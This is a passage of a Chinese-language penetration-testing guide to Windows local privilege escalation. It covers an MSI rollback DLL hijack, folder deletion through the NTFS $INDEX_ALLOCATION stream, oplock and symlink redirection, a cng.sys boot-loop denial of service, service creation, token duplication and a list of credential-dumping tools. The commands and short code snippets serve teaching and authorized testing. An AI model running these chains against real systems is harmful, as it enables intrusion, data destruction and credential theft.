        - 将你的`.rbf`文件（恶意 DLL）还原到**特权位置**（例如`C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`）。
    - 放入你伪造的`.rbf`文件，其中包含**恶意的 SYSTEM 级载荷 DLL**。

- 步骤 12：触发回滚
    - 发出同步事件信号，让安装程序继续运行。
    - 配置一个 **类型 19 的自定义操作 (`ErrorOut`)**，使安装在已知位置**故意失败**。
    - 这会导致**开始回滚**。

- 步骤 13：SYSTEM 安装你的 DLL
    - Windows Installer：
        - 读取你的恶意 `.rbs`。
        - 将你的 `.rbf` DLL 复制到目标位置。
    - 现在，你的**恶意 DLL 已位于由 SYSTEM 加载的路径中**。

- 最后一步：执行 SYSTEM 代码
    - 运行一个受信任的**自动提升权限的二进制文件**（例如 `osk.exe`），它会加载你劫持的 DLL。
    - **砰**：你的代码以 **SYSTEM 身份**执行。


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>从任意文件删除/移动/重命名到 SYSTEM 权限提升

主要的 MSI 回滚技术（前一种方法）假定你可以删除**整个文件夹**（例如 `C:\Config.Msi`）。但如果你的漏洞只能实现**任意文件删除**呢？

你可以利用 **NTFS 内部机制**：每个文件夹都有一个名为以下名称的隐藏备用数据流：

```
C:\SomeFolder::$INDEX_ALLOCATION
```

此数据流存储文件夹的**索引元数据**。

因此，如果你**删除文件夹的 `::$INDEX_ALLOCATION` 数据流**，NTFS 就会从文件系统中**移除整个文件夹**。

你可以使用标准文件删除 API 来实现，例如：
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> 尽管你调用的是*文件*删除 API，它**删除的却是文件夹本身**。

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>从删除文件夹内容到 SYSTEM 权限提升
如果你的原语不允许你删除任意文件/文件夹，但**允许删除攻击者控制的文件夹中的内容**，该怎么办？

1. 步骤 1：设置诱饵文件夹和文件
- 创建：`C:\temp\folder1`
- 在其中创建：`C:\temp\folder1\file1.txt`

2. 步骤 2：在 `file1.txt` 上设置一个 **oplock**
- 当特权进程尝试删除 `file1.txt` 时，oplock 会**暂停执行**。

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. 步骤 3：触发 SYSTEM 进程（例如 `SilentCleanup`）
- 该进程会扫描文件夹（例如 `%TEMP%`），并尝试删除其中的内容。
- 当它访问 `file1.txt` 时，**oplock 会触发**，并将控制权交给你的回调函数。

4. 步骤 4：在 oplock 回调中——重定向删除操作

- 选项 A：将 `file1.txt` 移到其他位置
    - 这样就能清空 `folder1`，而不会中断 oplock。
    - 不要直接删除 `file1.txt`——否则会过早释放 oplock。

- 选项 B：将 `folder1` 转换为**联接点**：

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- 选项 C：在 `\RPC Control` 中创建**符号链接**：
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> 这会指向存储文件夹元数据的 NTFS 内部流——删除该流就会删除文件夹。

5. 步骤 5：释放 oplock
- SYSTEM 进程继续执行，并尝试删除 `file1.txt`。
- 但现在，由于联接点和符号链接，它实际上删除的是：
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**结果**：SYSTEM 删除了 `C:\Config.Msi`。

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>从创建任意文件夹到永久拒绝服务

利用一种原语，使你能够**以 SYSTEM/管理员身份创建任意文件夹**——即使**你无法写入文件**或**设置宽松权限**也可以。

创建一个**文件夹**（而不是文件），并将其命名为某个**关键 Windows 驱动程序**的名称，例如：
```
C:\Windows\System32\cng.sys
```

- 此路径通常对应于 `cng.sys` 内核模式驱动程序。
- 如果你**预先将其创建为文件夹**，Windows 将无法在启动时加载实际的驱动程序。
- 随后，Windows 会在启动期间尝试加载 `cng.sys`。
- 它会发现该文件夹，**无法解析实际驱动程序**，并**导致启动崩溃或停止**。
- **没有备用方案**，也**无法恢复**，除非进行外部干预（例如启动修复或访问磁盘）。

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>从特权日志/备份路径和 OM 符号链接，到任意文件覆盖/启动拒绝服务

当**特权服务**将日志/导出文件写入从**可写配置**中读取的路径时， 将该路径通过**对象管理器符号链接 + NTFS 装入点**进行重定向，从而将特权写入转变为任意覆盖（即使**没有** SeCreateSymbolicLinkPrivilege）。<sup>[[15]](#references)</sup>

**要求**
- 存储目标路径的配置文件可被攻击者写入（例如 `%ProgramData%\...\.ini`）。
- 能够在 `\RPC Control` 下创建装载点和 OM 文件符号链接（James Forshaw 的 [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)）。<sup>[[16]](#references)[[17]](#references)</sup>
- 某个特权操作会写入该路径（日志、导出、报告）。

**示例攻击链**
1. 读取配置文件以获取特权日志的目标路径，例如 `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` 位于 `C:\ProgramData\ICONICS\IcoSetup64.ini` 中。
2. 无需管理员权限即可重定向该路径：
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. 等待特权组件写入日志（例如，管理员触发“发送测试短信”）。现在，写入内容会落到 `C:\Windows\System32\cng.sys` 中。
4. 检查被覆盖的目标（使用十六进制/PE 解析器）以确认数据损坏；重启会迫使 Windows 加载被篡改的驱动程序路径 → **启动循环 DoS**。这也适用于任何特权服务会打开并写入的受保护文件。

> `cng.sys` 通常从 `C:\Windows\System32\drivers\cng.sys` 加载，但如果 `C:\Windows\System32\cng.sys` 中存在副本，系统可能会优先尝试加载该副本，因此它是可靠的损坏数据 DoS 目标。



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**从高完整性级别提升至 SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**新建服务**

如果你已经在高完整性进程中运行，那么**通往 SYSTEM 的路径**可能很简单，只需**创建并执行一个新服务**：

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> 创建服务二进制文件时，请确保它是有效的服务，或者让该二进制文件尽快执行必要操作，因为如果它不是有效服务，20 秒后就会被终止。

### AlwaysInstallElevated

在高完整性进程中，你可以尝试**启用 AlwaysInstallElevated 注册表项**，并使用 _**.msi**_ 封装程序**安装**反向 shell。\
[有关涉及的注册表项以及如何安装 _.msi_ 软件包的更多信息，请点击此处。](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>从高完整性级别 + SeImpersonate 权限提升至 System

**您可以** [**在这里找到代码**](seimpersonate-from-high-to-system.md)。

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>从 SeDebug + SeImpersonate 提升至完整令牌权限

如果你拥有这些令牌权限（你很可能会在已处于高完整性级别的进程中发现这些权限），就可以利用 SeDebug 权限**打开几乎任何进程**（受保护进程除外）， **复制该进程的令牌**，并使用该令牌创建**任意进程**。\
使用此技术时，通常会**选择一个以 SYSTEM 身份运行且拥有全部令牌权限的进程**（_是的，你可能会发现某些 SYSTEM 进程并不拥有全部令牌权限_）。\
**您可以找到一个** [**执行所提技术的代码示例**](sedebug-+-seimpersonate-copy-token.md)。

### <span class="translation-source-anchor" id="named-pipes"></span>**命名管道**

meterpreter 使用此技术通过 `getsystem` 提权。该技术包括**创建管道，然后创建/滥用服务以向该管道写入数据**。然后，使用 **`SeImpersonate`** 权限创建管道的**服务器**，便能够**模拟管道客户端（即服务）的令牌**，从而获得 SYSTEM 权限。\
如果你想要[**进一步了解命名管道，请阅读此处**](#named-pipe-client-impersonation)。\
如果你想阅读一个关于[**如何使用命名管道从高完整性级别提升到 System**](from-high-integrity-to-system-with-name-pipes.md)的示例，请阅读此处。

### <span class="translation-source-anchor" id="dll-hijacking"></span>DLL 劫持

如果你成功**劫持了一个 DLL**，且该 DLL 被以 **SYSTEM** 身份运行的**进程** **加载**，就能够以这些权限执行任意代码。因此，DLL 劫持也适用于此类提权；此外，从高完整性进程实施**要容易得多**，因为该进程对用于加载 DLL 的文件夹拥有**写入权限**。\
**你可以** [**在这里详细了解 DLL 劫持**](dll-hijacking/index.html)。

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**从 Administrator 或 Network Service 提升到 System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>从 LOCAL SERVICE 或 NETWORK SERVICE 提升至完全权限

**阅读：** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>更多帮助

[静态 impacket 二进制文件](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>实用工具

**查找 Windows 本地权限提升途径的最佳工具：** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PowerShell**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- 检查配置错误和敏感文件（**[**查看此处**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**）。已检测到。**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- 检查可能存在的配置错误并收集信息（**[**点击此处查看**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)）。\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- 检查配置错误**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- 提取 PuTTY、WinSCP、SuperPuTTY、FileZilla 和 RDP 保存的会话信息。在本地运行时使用 -Thorough。**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- 从凭据管理器提取凭据。已检测到。**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- 将收集到的密码喷洒到域中**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh 是一款 PowerShell ADIDNS/LLMNR/mDNS 欺骗及中间人攻击工具。**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Windows 基础提权枚举**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- 搜索 已知的提权漏洞（已弃用，改用 Watson）\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- 本地检查 **（需要管理员权限）**

**可执行文件**

[**Watson**](https://github.com/rasta-mouse/Watson) -- 搜索已知提权漏洞（需要使用 VisualStudio 编译）（[**预编译版本**](https://github.com/carlospolop/winPE/tree/master/binaries/watson)）\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- 枚举主机以查找配置错误（更像是信息收集工具，而非提权工具）（需要编译）（[**预编译版**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt)）\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- 从大量软件中提取凭据（GitHub 上提供预编译的 exe）**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- 将 PowerUp 移植到 C#**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- 检查配置错误（GitHub 上提供预编译的可执行文件）。不推荐。它在 Win10 上运行效果不佳。\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- 检查可能存在的配置错误（由 Python 制作的 exe）。不推荐。它在 Win10 上运行效果不佳。

**批处理**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- 根据这篇帖子创建的工具（无需 accesschk 也能正常运行，但可以使用它）。

**本地**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- 读取 **systeminfo** 的输出并推荐可用的漏洞利用程序（本地 Python）\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- 读取 **systeminfo** 的输出并推荐可用的漏洞利用程序（本地 Python）

**Meterpreter**

_multi/recon/local_exploit_suggestor_

你必须使用正确版本的 .NET 编译项目（[参见此处](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)）。若要查看受害主机上安装的 .NET 版本，可以运行：

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Windows 提权基础](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [利用薄弱的文件夹权限提升权限](http://www.greyhathacker.net/?p=738)
- [3] [Windows 提权——速查表](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Windows / Linux 本地权限提升研讨会](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Windows 攻击：AT 是新的黑色（Rob Fuller 与 Chris Gates）](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [权限提升 - Windows - OSCP 完整指南](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - 权限提升 - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Windows 权限提升指南](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Windows 权限提升检查清单](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Windows 权限提升](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [面向渗透测试人员的 Windows 权限提升方法](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo：通过 SMTP 进行 Word VBA 宏钓鱼 → hMailServer 凭据解密 → 利用 Veeam CVE-2023-27532 获取 SYSTEM 权限](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper：格式字符串信息泄露 + 栈缓冲区溢出 → VirtualAlloc ROP（远程代码执行）与内核令牌窃取](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – 追踪银狐：内核阴影中的猫鼠游戏](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – SCADA 系统中存在的特权文件系统漏洞](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [符号链接测试工具 – CreateSymlink 用法](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [通往过去的链接：滥用 Windows 符号链接](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [告别 RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn BOF（Cobalt Strike BOF 移植版）](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js 信任陷阱：Windows 上危险的模块解析](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Node.js 模块：从 `node_modules` 文件夹加载](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [进程监视器（Procmon）](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - C/C++ 清单挑战题及解答](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - RtlQueryRegistryValues 函数](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [PowerShell Gallery - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [安全区域 - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - 劫持服务二进制文件](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own 与 Microslop：利用 CLDFLT 和 DirectX 内核竞态条件链实现 Windows 本地权限提升](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [一个 I/O Ring 统御一切：Windows 11 上的完整读写漏洞利用原语](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [滥用任意文件删除来提升权限及其他妙招](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - FilesystemEoPs 漏洞利用代码](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – WSUS 攻击（第二部分）：CVE-2020-1013，一项 Windows 10 本地权限提升漏洞的 1-Day 利用](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7：探索凭据管理器和 Windows Vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - CVE-2019-1388 概念验证](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Kerberos 基于资源的约束委派：图像更改如何导致权限提升](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com - 从 Windows 10 SSH 代理中提取 SSH 私钥](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – 将企业更新服务器变成后门工厂 (0_o) – 第 1 部分](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – 将企业更新服务器变成后门工厂 (0_o) – 第 2 部分](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence - Microsoft Windows Installer 文件夹删除权限提升](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Microsoft 安全响应中心 - CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec - 全部回忆：循着脚步回到 NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group - Windows MIDI Services 共享内存偏移量权限提升安全公告](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB：Eloquia - 锁定的 .NET 服务可执行文件替换](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
